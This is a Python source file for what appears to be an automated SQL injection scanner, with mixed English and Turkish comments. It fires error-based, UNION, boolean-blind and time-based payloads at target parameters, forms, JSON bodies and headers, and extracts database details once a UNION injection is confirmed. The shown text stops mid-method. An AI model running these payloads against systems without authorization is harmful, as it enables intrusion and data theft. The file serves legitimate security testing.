import html
import time
import logging
import random
import re
import statistics
import threading
from typing import List, Dict, Optional, Tuple
from urllib.parse import urlparse, parse_qsl

import requests as _requests

from websecure.scanners.base import BaseScanner, response_seconds
from websecure.core.mutator import Mutator
from websecure.core.response_analyzer import ResponseBehaviorAnalyzer, SQLErrorDetector
from websecure.core.timing_analyzer import TimingAnalyzer
from websecure.core.evidence_extractor import SQLiEvidenceExtractor
from websecure.scanners.sqli_probers import (  # Madde 5: bölünmüş modül (geriye dönük yeniden dışa aktarım)
    AdaptivePayloadMutator,
    OOBSQLiProber,
    SQLiExploiter,
    SchemaExtractor,
    SecondOrderSQLiProber,
    StackedQueryProber,
    StoredSQLiProber,
    _POLYGLOT_SQLI_PAYLOADS,
)

__all__ = [
    "SQLInjectionScanner", "run", "SQLiExploiter", "OOBSQLiProber", "StackedQueryProber",
    "SchemaExtractor", "SecondOrderSQLiProber", "StoredSQLiProber", "AdaptivePayloadMutator",
    "_POLYGLOT_SQLI_PAYLOADS",
]

logger = logging.getLogger(__name__)


def _sqli_severity_from_method(detection_method: str, confidence: str = "medium") -> str:
    """
    Map SQLi detection method + confidence to proper CVSS-aligned severity.

    Rationale:
    - Critical: Data extraction CONFIRMED (union, schema dump, sqlmap verify, stacked)
    - High:     Injection confirmed but data not directly extracted
                (error-based, boolean-blind, time-based 3/3 confirmed, OOB pending)
    - Medium:   Tentative signal only — unknown method with low confidence
    """
    dm = (detection_method or "").lower()
    if dm in ("union_based", "schema_extraction", "sqlmap_confirmed", "stacked_query"):
        return "Critical"
    if dm in (
        "error_based", "json_error", "header_error",
        "adaptive_waf_bypass", "boolean_blind", "oob_dns",
        "time_based", "json_time", "header_time",
    ):
        # time_based 3/3 tekrar doğrulamalı (_verify_time_based) → High (CVSS ~8.1)
        # Blind injection = full exploitation path exists even without direct read
        return "High"
    # Unknown method — derive from confidence
    conf_map = {"confirmed": "Critical", "high": "High", "medium": "Medium", "low": "Low"}
    return conf_map.get((confidence or "").lower(), "High")


class SQLInjectionScanner(BaseScanner):
    """
    Robust SQL Injection Scanner.
    Features:
    - Error-based detection with baseline comparison (no false positives)
    - Boolean-based blind detection (content length/hash comparison)
    - Time-based blind detection with dynamic threshold (baseline + delta)
    - WAF Evasion integration via Mutator
    - Parallel payload testing via BaseScanner.run_parallel_probes()
    """

    name = "sqli"
    phase = "offensive"

    MAX_WORKERS = 5          # parallel threads for payload testing
    TIME_DELTA = 3.0         # seconds above baseline to flag time-based
    MAX_FORM_PAYLOADS = 12   # payload cap per form input (hata-tabanlı kısım)
    MAX_FORM_TIME_PAYLOADS = 4  # + DB ailesi başına bir zaman-tabanlı (blind) payload
    # Zaman-tabanlı aile anahtarları (MySQL, MSSQL, PostgreSQL, Oracle) — sırayla.
    _TIME_FAMILIES = ("SLEEP(", "WAITFOR", "PG_SLEEP", "DBMS_PIPE")
    # Koşul/veri-çıkarma bağımlı varyantlar (yanlış dalda hiç uyumaz) form taramasına uygun değil.
    _TIME_DEP_MARKERS = ("IF(", "CASE WHEN", "COUNT(", "SUBSTRING", "LENGTH(", "ASCII(", "1=2", "WS_")
    _NAT_VAR_CACHE_TTL = 300  # seconds before natural-variation cache expires
    _TIMING_CACHE_TTL  = 300  # seconds before baseline-timing cache expires

    def __init__(self, session=None, results=None, debug=False):
        super().__init__(session, results, debug)
        self.payloads = self._load_payloads()
        # Per-instance cache: url -> (mean, stdev, timestamp) so _measure_natural_variation
        # runs 4 HTTP requests ONCE per URL instead of once per parameter.
        # Entries expire after _NAT_VAR_CACHE_TTL seconds to prevent stale measurements
        # during long scans with changing server behaviour.
        self._nat_var_cache: Dict[str, Tuple[float, float, float]] = {}
        self._nat_var_lock = threading.Lock()
        # Separate timing baseline cache (mean_s, stdev_s, timestamp) per URL.
        # Prevents the single-sample distortion problem where fetch_baseline() returns
        # a cached response (~0 ms), making time_threshold artificially low and causing
        # excessive false-positive first-pass triggers in time-based detection.
        self._timing_baseline_cache: Dict[str, Tuple[float, float, float]] = {}
        self._timing_baseline_lock = threading.Lock()
        # Plan B: Nessus-style response behaviour analysis + statistical timing
        self._rba = ResponseBehaviorAnalyzer(self.session)
        self._timing = TimingAnalyzer(self.session, baseline_n=4)
        # İşbirlikçi süre sınırı (time.monotonic tabanlı mutlak an; None = sınırsız).
        # Faz watchdog'u fazı ZORLA terk etmeden ÖNCE tarayıcı kendi bitirsin:
        # gerçek uçlar + formlar önce, pahalı ek alt-taramalar kalan sürede.
        self._deadline: Optional[float] = None

    def _load_payloads(self) -> List[str]:
        """Loads SQLi payloads. Falls back to built-in list if wordlist unavailable."""
        try:
            from websecure.core.payloads import get_payloads
            loaded = get_payloads("sqli")
            if loaded:
                # WAF varsa imza payload'larını (' OR '1'='1 …) bypass varyantlarıyla
                # genişlet; WAF yoksa no-op (benchmark/temiz hedef aynen).
                return self.waf_evade("sqli", loaded)
        except (ImportError, OSError, ValueError) as exc:
            logger.warning(f"[SQLi] Could not load external payloads, using built-in: {exc!r}")
        return self.waf_evade("sqli", [
            "'", '"', "')", '");',
            "' OR '1'='1", '" OR "1"="1',
            "' OR 1=1--", '" OR 1=1--',
            "' UNION SELECT 1,2,3--", '" UNION SELECT 1,2,3--',
            "' AND 1=0 UNION SELECT 1,version()--",
            "'; WAITFOR DELAY '0:0:5'--",   # MSSQL time-based
            "'; SELECT SLEEP(5)--",          # MySQL time-based
            "' || pg_sleep(5)--",            # PostgreSQL time-based
        ])

    def _extract_error_fingerprints(self, text: str) -> set:
        """Return the set of (db, label) DB-error fingerprints in ``text``.

        Delegates to the canonical ``SQLErrorDetector`` (16-DB library shared with
        ResponseBehaviorAnalyzer) instead of a private copy. ``label`` is the stable
        ``"<DB>:<index>"`` token from the detector, so set-differencing an injected
        response against the baseline stays consistent; consumers read element ``[0]``
        for the DB name exactly as before.
        """
        return {
            (label.split(":", 1)[0], label)
            for label in SQLErrorDetector.extract_fingerprints(text)
        }

    def _form_payload_set(self) -> List[str]:
        """Form alanı başına gönderilecek payload kümesi.

        Eskiden ``self.payloads[:12]`` idi — wordlist'in ilk 12 satırı yalnız
        tırnak/hata-tabanlı olduğundan aşağıdaki zaman-tabanlı dal formlarda HİÇ
        tetiklenemiyordu: hata mesajı göstermeyen (blind) form SQLi'si kaçıyordu.
        Şimdi: ilk N hata-tabanlı + DB ailesi başına koşulsuz bir zaman payload'ı.
        """
        error_part = [p for p in self.payloads if not self._is_time_payload(p)][: self.MAX_FORM_PAYLOADS]
        time_part: List[str] = []
        # MySQL'de `x AND SLEEP()` x yanlışsa (boş/uyuşmayan alan) kısa devreyle hiç
        # uyumaz; türetilmiş tablo `(SELECT * FROM (SELECT(SLEEP(n)))a)` koşuldan
        # bağımsız bir kez çalışır → önce o tercih edilir.
        preferred = {"SLEEP(": "SELECT(SLEEP"}
        for fam in self._TIME_FAMILIES:
            if len(time_part) >= self.MAX_FORM_TIME_PAYLOADS:
                break
            cands = [p for p in self.payloads
                     if fam in p.upper() and self._is_time_payload(p)
                     and not any(m in p.upper() for m in self._TIME_DEP_MARKERS)
                     and p not in time_part]
            pref = preferred.get(fam)
            cands.sort(key=lambda p: 0 if (pref and pref in p.upper()) else 1)  # stable
            if cands:
                time_part.append(cands[0])
        return error_part + time_part

    def _is_time_payload(self, payload: str) -> bool:
        p = payload.upper()
        return any(kw in p for kw in ("SLEEP", "WAITFOR", "PG_SLEEP", "DBMS_PIPE"))


    # Max columns to try for UNION-based probing
    _UNION_MAX_COLS = 10

    def _try_union_based(self, url: str, param: str) -> Optional[Tuple[str, str, Dict]]:
        """
        Attempt UNION-based SQLi by probing column counts 1-N.
        Returns (payload, evidence, extracted_data) if successful.

        Sandwich-marker yaklaşımı:
          Aşama 1 — reflection guard (sahte echo'yu önle)
          Aşama 2 — sütun sayısı probe (basit marker ile)
          Aşama 3 — extraction: version/user/db/tables (@@WSST@@...@@WSEN@@ ile)
        """
        marker = "wsunion1337"

        # --- Aşama 1: Reflection guard ---
        control = "wsrefl" + str(random.randint(10000, 99999))
        try:
            cresp = self.session.get(self.inject_param(url, param, control), timeout=10)
            if control in (cresp.text or ""):
                logger.debug(
                    "[SQLi] Union aborted: param %r reflects input — avoiding reflection FP", param
                )
                return None
        except _requests.exceptions.RequestException as exc:
            # Koruma ölçülemediyse güvenle VARSAYMA: eskiden burada devam ediliyordu
            # → yük altında kontrol isteği düşünce girdiyi (HTML-escape'li) yansıtan
            # güvenli sayfada marker görülüp sahte 'Union-Based SQLi (Critical)' çıkıyordu.
            logger.debug(f"[SQLi] Union reflection control failed — union atlandı: {exc!r}")
            return None

        # --- Aşama 2: Sütun sayısı + quote tipi bul ---
        confirmed_cols: Optional[int] = None
        confirmed_quote: Optional[str] = None
        confirmed_payload: Optional[str] = None

        for cols in range(1, self._UNION_MAX_COLS + 1):
            null_cols = ["NULL"] * cols
            null_cols[0] = f"'{marker}'"
            union_str = ",".join(null_cols)
            for quote in ("'", '"', ""):
                payload = f"{quote} UNION SELECT {union_str}-- -"
                try:
                    resp = self.session.get(self.inject_param(url, param, payload), timeout=10)
                    # Payload'ın KENDİ yansımasını (ham + HTML-escape'li) çıkar: marker
                    # yalnız veritabanı çıktısı olarak görünüyorsa kanıttır.
                    _body = (resp.text or "")
                    for _refl in (payload, html.escape(payload), html.escape(payload, quote=False)):
                        if _refl:
                            _body = _body.replace(_refl, "")
                    if marker in _body:
                        confirmed_cols  = cols
                        confirmed_quote = quote
                        confirmed_payload = payload
                        logger.info(
                            "[SQLi] Union confirmed: cols=%d quote=%r url=%s param=%s",
                            cols, quote, url, param,
                        )
                        break
                except _requests.exceptions.RequestException as exc:
                    logger.debug(f"[SQLi] Union probe failed cols={cols}: {exc!r}")
            if confirmed_cols:
                break

        if not confirmed_cols:
            return None

        # --- Aşama 3: Sandwich-marker ile gerçek veri çıkar ---
        # DB tipini error fingerprint'ten tahmin et (yoksa mysql varsay)
        db_hint = self._detect_db_hint(url, param)
        extractor = SQLiEvidenceExtractor()
        extracted: Dict = {}
        try:
            extracted = extractor.extract(
                url=url,
                param=param,
                session=self.session,
                inject_fn=self.inject_param,
                cols=confirmed_cols,
                quote=confirmed_quote or "'",
                db_hint=db_hint,
            )
        except Exception as exc:
            logger.debug("[SQLi] Evidence extraction error: %r", exc)

        summary = extractor.format_summary(extracted)
        evidence = (
            f"Union-based: marker '{marker}' confirmed with {confirmed_cols}-column "
            f"UNION SELECT (reflection guard passed)"
        )
        if summary:
            evidence += f" | {summary}"

        return confirmed_payload, evidence, extracted

    def _detect_db_hint(self, url: str, param: str) -> str:
        """
        Daha önce tespit edilen error fingerprint'ten DB tipini tahmin eder.
        Bulamazsa 'mysql' döner (en yaygın).
        """
        try:
            resp = self.session.get(self.inject_param(url, param, "'"), timeout=8)
            body = (resp.text or "").lower()
            if "ora-" in body or "oracle" in body:
                return "oracle"
            if "mssql" in body or "microsoft sql" in body or "sqlserver" in body:
                return "mssql"
            if "postgresql" in body or "pg_" in body:
                return "postgresql"
            if "sqlite" in body:
                return "sqlite"
        except Exception as _swallowed:
            logger.debug("%s yutuldu: %r", "scanners.sqli._detect_db_hint", _swallowed)
        return "mysql"

    # Boolean-blind payloads: (true_payload, false_payload)
    _BOOL_PAIRS: List[Tuple[str, str]] = [
        ("' AND 1=1--",   "' AND 1=2--"),
        ("' AND 'a'='a",  "' AND 'a'='b"),
        ("\" AND 1=1--",  "\" AND 1=2--"),
        ("1 AND 1=1",     "1 AND 1=2"),
        ("' OR 1=1--",    "' OR 1=2--"),
    ]
    # Minimum absolute difference (bytes) to consider a boolean-blind hit real.
    # The dynamic stddev guard below is the primary gate; this is a hard floor.
    # 20 bytes is sufficient — most injections produce at least this much delta,
    # and stddev guard already filters random noise from dynamic content.
    _BOOL_MIN_DIFF_BYTES = 20

    def _measure_natural_variation(self, url: str, n: int = 4) -> Tuple[float, float]:
        """
        Sample n benign baseline requests and return (mean_len, stddev_len).
        Result is cached per URL so multiple parameters on the same endpoint
        don't trigger redundant HTTP requests (saves ~4 requests per extra param).
        Cache expires after _NAT_VAR_CACHE_TTL seconds to prevent stale data
        during long scans where server responses may change.
        """
        now = time.monotonic()
        with self._nat_var_lock:
            if url in self._nat_var_cache:
                mean, stdev, ts = self._nat_var_cache[url]
                if now - ts < self._NAT_VAR_CACHE_TTL:
                    return mean, stdev
                # Stale — remove and re-sample
                del self._nat_var_cache[url]

        lengths: List[int] = []
        for _ in range(n):
            try:
                r = self.session.get(url, timeout=10)
                lengths.append(len(r.text))
            except _requests.exceptions.RequestException as _fix_e:
                logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")
        if len(lengths) < 2:
            mean = float(lengths[0]) if lengths else 0.0
            result = (mean, mean * 0.15, time.monotonic())
        else:
            mean = statistics.mean(lengths)
            stdev = statistics.stdev(lengths)
            result = (mean, stdev, time.monotonic())

        with self._nat_var_lock:
            self._nat_var_cache[url] = result
        return result[0], result[1]

    def _get_response_sample(self, url: str, param: str, value: str) -> Optional[Tuple[int, int]]:
        """`value` enjekte et → (durum kodu, gövde uzunluğu); hata ya da güvenilmez
        örnek (0 / 429 / 5xx geçici yanıt) ise None."""
        try:
            r = self.session.get(self.inject_param(url, param, value), timeout=10)
        except _requests.exceptions.RequestException as exc:
            logger.debug(f"[SQLi] _get_response_sample error ({url} param={param}): {exc!r}")
            return None
        st = int(getattr(r, "status_code", 0) or 0)
        if st == 0 or st == 429 or st in (502, 503, 504):
            return None
        return st, len(r.text or "")


    def _boolean_blind_test(self, url: str, param: str, value: str) -> Optional[Dict]:
        """
        True/False payload pair approach with confidence metric.
        Tests at least 3 pairs and requires consistent, statistically significant difference.
        Returns a finding dict or None.
        """
        true_payloads = [
            f"{value}' AND '1'='1",
            f"{value}' AND 1=1--",
            f"{value}\" AND \"1\"=\"1",
        ]
        false_payloads = [
            f"{value}' AND '1'='2",
            f"{value}' AND 1=2--",
            f"{value}\" AND \"1\"=\"2",
        ]

        # Baseline (durum + uzunluk)
        base = self._get_response_sample(url, param, value)
        if base is None:
            return None
        base_status, baseline_len = base

        def _pair_signal(tp: str, fp: str) -> Optional[Tuple[int, int]]:
            """Tek çift sinyali: iki yanıt da baseline ile AYNI durum kodunda, TRUE
            baseline'a yakın, FALSE belirgin farklı. Aksi halde None.

            Eskiden 3 çiftin uzunluk ORTALAMASI alınıyordu ve durum kodu yok
            sayılıyordu: yük altında tek bir geçici hata/blok sayfası (~300 B)
            false ortalamasını düşürüp parametreyi hiç işlemeyen statik sayfada
            'Boolean-Blind SQLi (High)' üretiyordu (e2e: /?term=, /?lang= ...).
            """
            ts = self._get_response_sample(url, param, tp)
            fs = self._get_response_sample(url, param, fp)
            if ts is None or fs is None:
                return None
            (t_st, tl), (f_st, fl) = ts, fs
            if t_st != base_status or f_st != base_status:
                return None
            tol = max(20, int(baseline_len * 0.02))   # doğal dalgalanma toleransı
            d = abs(tl - fl)
            if abs(tl - baseline_len) > tol or d <= 50 or d / max(tl, 1) <= 0.05:
                return None
            return tl, fl

        true_lens: List[float] = []
        false_lens: List[float] = []
        for tp, fp in zip(true_payloads, false_payloads, strict=False):
            sig = _pair_signal(tp, fp)
            # Tekrar doğrulama: aynı çift ikinci kez de aynı ayrımı vermeli
            # (tek seferlik geçici yanıt sapmasını eler).
            if sig is None or _pair_signal(tp, fp) is None:
                continue
            true_lens.append(float(sig[0]))
            false_lens.append(float(sig[1]))

        if not true_lens or not false_lens:
            return None

        avg_true = sum(true_lens) / len(true_lens)
        avg_false = sum(false_lens) / len(false_lens)

        diff = abs(avg_true - avg_false)
        diff_pct = diff / max(avg_true, 1)

        # True payload should be close to baseline; false payload should differ
        baseline_diff_true = abs(baseline_len - avg_true)
        baseline_diff_false = abs(baseline_len - avg_false)

        if diff > 50 and diff_pct > 0.05 and baseline_diff_true < baseline_diff_false:
            confidence = "high" if diff_pct > 0.15 else "medium"
            return {
                "type": "Boolean-based Blind SQLi",
                "confidence": confidence,
                "severity": "High" if diff_pct > 0.15 else "Medium",
                "evidence": {
                    "true_avg_len": avg_true,
                    "false_avg_len": avg_false,
                    "diff": diff,
                    "diff_pct": f"{diff_pct:.1%}",
                },
            }
        return None

    def _is_boolean_blind(self, url: str, param: str,
                          baseline_len: int) -> Optional[Tuple[str, str]]:
        """
        Compare TRUE vs FALSE condition response lengths.

        Detection requires ALL of:
          1. |len_true - len_false| >= _BOOL_MIN_DIFF_BYTES  (hard floor)
          2. diff > natural_mean + 3 * natural_stdev          (dynamic guard)
          3. Cross-validation: a second independent pair confirms the pattern
             (len_true2 ~ len_true AND len_false2 ~ len_false)

        Returns (payload, evidence) only when all gates pass.
        """
        # Measure natural content churn (4 benign requests)
        nat_mean, nat_stdev = self._measure_natural_variation(url)
        # Gate: signal must exceed natural churn by 3 sigma
        dynamic_threshold = nat_mean + 3.0 * nat_stdev

        candidate: Optional[Tuple[str, str, int, int]] = None  # (true_pl, false_pl, len_t, len_f)

        for true_pl, false_pl in self._BOOL_PAIRS:
            try:
                r_true  = self.session.get(self.inject_param(url, param, true_pl),  timeout=10)
                r_false = self.session.get(self.inject_param(url, param, false_pl), timeout=10)
                len_true  = len(r_true.text)
                len_false = len(r_false.text)
                diff = abs(len_true - len_false)

                if diff < self._BOOL_MIN_DIFF_BYTES:
                    continue
                if diff <= dynamic_threshold:
                    continue

                # First-pass hit — record for cross-validation
                candidate = (true_pl, false_pl, len_true, len_false)
                break
            except _requests.exceptions.RequestException as exc:
                logger.debug(f"[SQLi] Boolean probe error ({url}): {exc!r}")
                continue

        if candidate is None:
            return None

        true_pl, false_pl, len_true1, len_false1 = candidate

        # Cross-validation: repeat the winning pair independently
        try:
            r_true2  = self.session.get(self.inject_param(url, param, true_pl),  timeout=10)
            r_false2 = self.session.get(self.inject_param(url, param, false_pl), timeout=10)
            len_true2  = len(r_true2.text)
            len_false2 = len(r_false2.text)

            # TRUE responses should be similar to each other
            true_stable  = abs(len_true1  - len_true2)  <= max(nat_stdev * 2, 30)
            # FALSE responses should be similar to each other
            false_stable = abs(len_false1 - len_false2) <= max(nat_stdev * 2, 30)
            # TRUE and FALSE responses must still differ
            cross_diff   = abs(len_true2 - len_false2)

            if not (true_stable and false_stable and cross_diff >= self._BOOL_MIN_DIFF_BYTES):
                logger.debug(
                    f"[SQLi] Boolean-blind cross-validation FAILED for {url} param={param} "
                    f"true_stable={true_stable} false_stable={false_stable} cross_diff={cross_diff}"
                )
                return None

        except _requests.exceptions.RequestException as exc:
            logger.debug(f"[SQLi] Boolean cross-validation error ({url}): {exc!r}")
            return None

        diff_final = abs(len_true2 - len_false2)
        evidence = (
            f"Boolean-blind (cross-validated): "
            f"TRUE={len_true1}B/{len_true2}B, FALSE={len_false1}B/{len_false2}B, "
            f"diff={diff_final}B | natural_stdev={nat_stdev:.1f}B, threshold={dynamic_threshold:.0f}B"
        )
        return true_pl, evidence

    def _measure_baseline_timing(self, url: str, n: int = 3) -> Tuple[float, float]:
        """
        Measure n baseline (non-injected) request times to compute mean + stdev.
        Used to set a statistically robust threshold for time-based SQLi detection.
        Returns (mean_seconds, stdev_seconds).
        """
        times: List[float] = []
        for _ in range(n):
            t0 = time.time()
            try:
                _r = self.session.get(url, timeout=15)
                _el = response_seconds(_r, time.time() - t0)
                if _el is not None:
                    times.append(_el)
            except _requests.exceptions.RequestException as _fix_e:
                logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")
        if len(times) < 2:
            mean = times[0] if times else 1.0
            return mean, mean * 0.2
        mean = statistics.mean(times)
        stdev = statistics.stdev(times)
        return mean, stdev

    def _get_time_threshold(self, url: str) -> float:
        """
        Return the statistically calibrated time-delay threshold for `url`.

        Uses a cached 3-sample baseline (TTL: _TIMING_CACHE_TTL seconds) so the
        measurement is shared across all parameters on the same endpoint.

        This fixes the single-sample distortion bug: when fetch_baseline() returns
        a cached response in ~0 ms, computing `baseline_time + TIME_DELTA` yields
        TIME_DELTA (3 s) even for servers that naturally respond in 5+ s, causing
        every payload to trip the first-pass gate and trigger expensive verification.

        Formula: max(mean + 3*stdev, mean + TIME_DELTA, 2.0)
        """
        now = time.monotonic()
        with self._timing_baseline_lock:
            if url in self._timing_baseline_cache:
                bl_mean, bl_stdev, ts = self._timing_baseline_cache[url]
                if now - ts < self._TIMING_CACHE_TTL:
                    return max(bl_mean + 3.0 * bl_stdev, bl_mean + self.TIME_DELTA, 2.0)
                del self._timing_baseline_cache[url]

        bl_mean, bl_stdev = self._measure_baseline_timing(url, n=3)
        with self._timing_baseline_lock:
            self._timing_baseline_cache[url] = (bl_mean, bl_stdev, time.monotonic())
        return max(bl_mean + 3.0 * bl_stdev, bl_mean + self.TIME_DELTA, 2.0)

    def _verify_time_based(
        self,
        url: str,
        param_name: str,
        payload: str,
        time_threshold: float,
        n: int = 3,
        min_hits: int = 3,
    ) -> bool:
        """
        Triple-confirmation time-based SQLi verification.

        Re-send the time-based payload n times; require ALL n hits (min_hits=3/3)
        to exceed the dynamic threshold: baseline_mean + 3*baseline_stdev, or at
        minimum 4 seconds, whichever is higher.

        Eliminates single-spike and double-spike false positives caused by
        transient network latency or server hiccups.
        """
        def _send(p, timeout):
            return self.session.get(self.inject_param(url, param_name, p), timeout=timeout)
        return self._confirm_time_channel(url, _send, payload, time_threshold,
                                          n=n, min_hits=min_hits, control=False)

    @staticmethod
    def _zero_delay_variant(payload: str) -> Optional[str]:
        """Aynı payload'ın gecikmesiz (SLEEP(0)/pg_sleep(0)/WAITFOR 0) kontrol eşi."""
        ctrl = re.sub(r"(?i)\b(sleep|pg_sleep)\(\s*\d+(?:\.\d+)?\s*\)", r"\1(0)", payload)
        ctrl = re.sub(r"(?i)(waitfor\s+delay\s+')[0-9:]+(')", r"\g<1>0:0:0\2", ctrl)
        return ctrl if ctrl != payload else None

    def _confirm_time_channel(self, url: str, send, payload: str, time_threshold: float,
                              n: int = 3, min_hits: int = 3, control: bool = True) -> bool:
        """Zaman-tabanlı tekil gözlemi doğrular: payload n kez TEKRAR gecikmeli olmalı,
        (control=True) gecikmesiz eşi ise HIZLI dönmeli. `send(payload, timeout)` yanıt
        döner. O7b tur-2: header/JSON dalları tek yavaş yanıtla (juice yeniden
        başlarken 182 sn) "Critical SQLi" yazıyordu."""
        # Compute dynamic threshold from baseline timing
        bl_mean, bl_stdev = self._measure_baseline_timing(url, n=3)
        dynamic_threshold = max(bl_mean + 3.0 * bl_stdev, 4.0, time_threshold)

        # WAF/ban status codes. A slow response that is actually a WAF block
        # page (Cloudflare 403, rate-limit 429/503 …) is NOT evidence of a SQL
        # delay — under an active WAF every confirm probe can be throttled past
        # the threshold or 403'd, which previously produced bogus 3/3 time-based
        # "confirmations" (observed on a Cloudflare target returning 1266× 403).
        _BLOCK_STATUS = frozenset({403, 406, 409, 419, 429, 503, 509})

        hits = 0
        blocked = 0
        for _ in range(n):
            t0 = time.time()
            try:
                resp = send(payload, dynamic_threshold + 8)
                elapsed = response_seconds(resp, time.time() - t0)
                if elapsed is None or resp.status_code in _BLOCK_STATUS:
                    # WAF interference, not a SQL-induced delay → never a hit.
                    blocked += 1
                    continue
                if elapsed >= dynamic_threshold:
                    hits += 1
            except _requests.exceptions.Timeout:
                # A timeout is only delay-evidence if we are not being actively
                # blocked. Count it, but the blocked-gate below still vetoes a
                # confirmation when the channel is dominated by WAF blocks.
                hits += 1
            except _requests.exceptions.RequestException as _fix_e:
                logger.debug(f"[scanners.sqli] {type(_fix_e).__name__}: {_fix_e!r}")
        # If any probe was WAF-blocked, a full min_hits/n confirmation is
        # untrustworthy — the timing channel is contaminated. Require a clean run.
        if blocked > 0:
            logger.debug(
                "[scanners.sqli] time-based confirm aborted: %d/%d probes WAF-blocked",
                blocked, n,
            )
            return False
        if hits < min_hits:
            return False
        if control:
            ctrl = self._zero_delay_variant(payload)
            if ctrl is not None:
                t0 = time.time()
                try:
                    _cr = send(ctrl, dynamic_threshold + 8)
                except _requests.exceptions.RequestException:
                    return False  # kontrol bile yanıtlanmıyor → kanal güvenilmez
                _ce = response_seconds(_cr, time.time() - t0)
                if _ce is None or _ce >= dynamic_threshold:
                    return False  # gecikme payload'a bağlı değil (hedef genel yavaş)
        return True

    def _time_up(self, reserve: float = 0.0) -> bool:
        """Süre sınırı (reserve sn önceden) doldu mu? Sınır yoksa hep False."""
        return self._deadline is not None and time.monotonic() + reserve >= self._deadline

    def run(self, url, **kwargs):
        urls = url if isinstance(url, list) else [url]
        _dl = kwargs.get("deadline")
        self._deadline = float(_dl) if isinstance(_dl, (int, float)) else None
        # Formlar (login/arama POST gövdeleri) çoğu hedefte en değerli SQLi yüzeyidir;
        # URL taraması bütçeyi tüketip formları AÇ bırakmasın → sürenin ~%35'i ayrılır.
        _form_reserve = 0.0
        if self._deadline is not None:
            _form_reserve = max(0.0, (self._deadline - time.monotonic()) * 0.35)
        for i, u in enumerate(urls):
            if self._time_up(reserve=_form_reserve):
                logger.info("[SQLi] Süre bütçesi: %d/%d URL tarandı, kalanlar atlandı "
                            "(öncelik sırası korunarak)", i, len(urls))
                break
            self.scan_url(u)
        # CMDi burada DEĞİL — kendi `cmdi` fazı (CmdiScanner) tek kaynaktır.

        # forms_meta iki biçim taşır: sayfa sarmalayıcı {"url","forms":[...]} ve
        # tarayıcının ürettiği düz form {"url","action","method","inputs"}.
        all_forms = []
        for page in self.results.get("forms_meta") or []:
            if not isinstance(page, dict):
                continue
            if isinstance(page.get("forms"), list):
                all_forms.extend(f for f in page["forms"] if isinstance(f, dict))
            elif "action" in page or "inputs" in page:
                all_forms.append(page)
        if all_forms and not self._time_up():
            self.scan_forms(all_forms)

        # --- Adım 3 eklentileri: OOB / Stacked / Adaptive / SQLMap ---------
        # --- Adım 4: Second-order & Stored SQLi probing ----------------------
        # Her alt-tarama kalan süreyi kendi döngüsünde de kontrol eder.
        for _extra in (self._run_oob_phase, self._run_stacked_query_phase,
                       self._run_adaptive_scan, self._run_second_order_phase,
                       self._run_stored_sqli_phase):
            if self._time_up():
                logger.info("[SQLi] Süre bütçesi doldu — ek alt-taramalar atlandı")
                return
            _extra(urls)

    def scan_url(self, url: str):
        parsed = urlparse(url)
        params = parse_qsl(parsed.query)
        if not params:
            return

        logger.info(f"[SQLi] Scanning URL params: {url}")

        # Baseline — proper error handling via fetch_baseline()
        baseline_resp = self.fetch_baseline(url, timeout=10)
        if not baseline_resp:
            return
        baseline_errors = self._extract_error_fingerprints(baseline_resp.text)
        # Use statistically calibrated threshold (3-sample mean + 3σ) instead of a
        # single cached fetch time, which would be ~0 ms and make TIME_DELTA too low.
        time_threshold = self._get_time_threshold(url)
        baseline_len = len(baseline_resp.text) if baseline_resp.text else 0

        for param_name, _ in params:
            # Error-based + time-based (all payloads in parallel)
            self._test_param_parallel(
                url, param_name, baseline_errors, time_threshold
            )

            # Plan B: RBA differential analysis — catches error responses that
            # don't match known DB signatures (custom error pages, hidden errors)
            self._rba_differential_scan(url, param_name)

            # Plan B: enhanced timing with statistical cross-validation
            self._enhanced_timing_scan(url, param_name)

            # Union-based detection — independent of error results
            union_result = self._try_union_based(url, param_name)
            if union_result:
                payload, evidence, extracted = union_result
                self.report_finding(
                    vuln_type="SQL Injection (Union-Based)",
                    url=url,
                    param=param_name,
                    payload=payload,
                    severity="Critical",
                    evidence=evidence,
                    detection_method="union_based",
                    verified=True,
                    confidence="confirmed",
                    extracted_data=extracted if extracted else None,
                )

            # Boolean-blind fallback — independent, always run
            bool_result = self._is_boolean_blind(url, param_name, baseline_len)
            if bool_result:
                payload, evidence = bool_result
                self.report_finding(
                    vuln_type="SQL Injection (Boolean-Blind)",
                    url=url,
                    param=param_name,
                    payload=payload,
                    severity="Critical",
                    evidence=evidence,
                    detection_method="boolean_blind",
                    verified=True,
                    confidence="high",
                )

            # Complementary boolean-blind test using value-anchored pairs (3-pair method)
            # Runs only when the param has an original value to anchor against
            original_value = dict(params).get(param_name, "1")
            bool_test_result = self._boolean_blind_test(url, param_name, original_value)
            if bool_test_result:
                ev = bool_test_result.get("evidence", {})
                t_avg = ev.get("true_avg_len", 0)
                f_avg = ev.get("false_avg_len", 0)
                ev_diff = ev.get("diff", 0)
                evidence_str = (
                    f"Boolean-blind (3-pair value-anchored): "
                    f"true_avg={t_avg:.0f}B, false_avg={f_avg:.0f}B, "
                    f"diff={ev_diff:.0f}B ({ev.get('diff_pct', '?')})"
                )
                self.report_finding(
                    vuln_type="SQL Injection (Boolean-Blind, Value-Anchored)",
                    url=url,
                    param=param_name,
                    payload=f"{original_value}' AND '1'='1 vs '1'='2",
                    severity=bool_test_result.get("severity", "High"),
                    evidence=evidence_str,
                    detection_method="boolean_blind_value_anchored",
                    verified=True,
                    confidence=bool_test_result.get("confidence", "medium"),
                )

        # JSON body injection — test params as JSON payload
        self._scan_json_body(url, params, baseline_errors, time_threshold)

        # HTTP header injection — inject into common headers
        self._scan_header_injection(url, baseline_errors, time_threshold)

    # -------------------------------------------------------------------------
    # Plan B: RBA differential analysis
    # -------------------------------------------------------------------------

    # Focused probe set for differential analysis — covers all major DBs without
    # relying on known error signatures (catches custom error pages too)
    _RBA_PROBE_PAYLOADS: List[str] = [
        "'",
        '"',
        "' OR '1'='1",
        "' AND 1=CONVERT(int,@@version)--",
        "' AND extractvalue(1,concat(0x7e,version()))--",
        "1 AND 1=2",
        "' UNION SELECT NULL--",
        "' UNION SELECT NULL,NULL--",
        "'; SELECT 1--",
        "1' AND SLEEP(0)--",
    ]

    def _rba_differential_scan(self, url: str, param_name: str) -> None:
        """
        Nessus-style: compare baseline vs injected response structure.
        Detects injection even when DB errors are custom-paged or hidden.
        Runs per-param with a shared RBA instance.
        """
        baseline = self._rba.capture_baseline(url, param_name, n_samples=2, timeout=10)
        if baseline is None:
            return

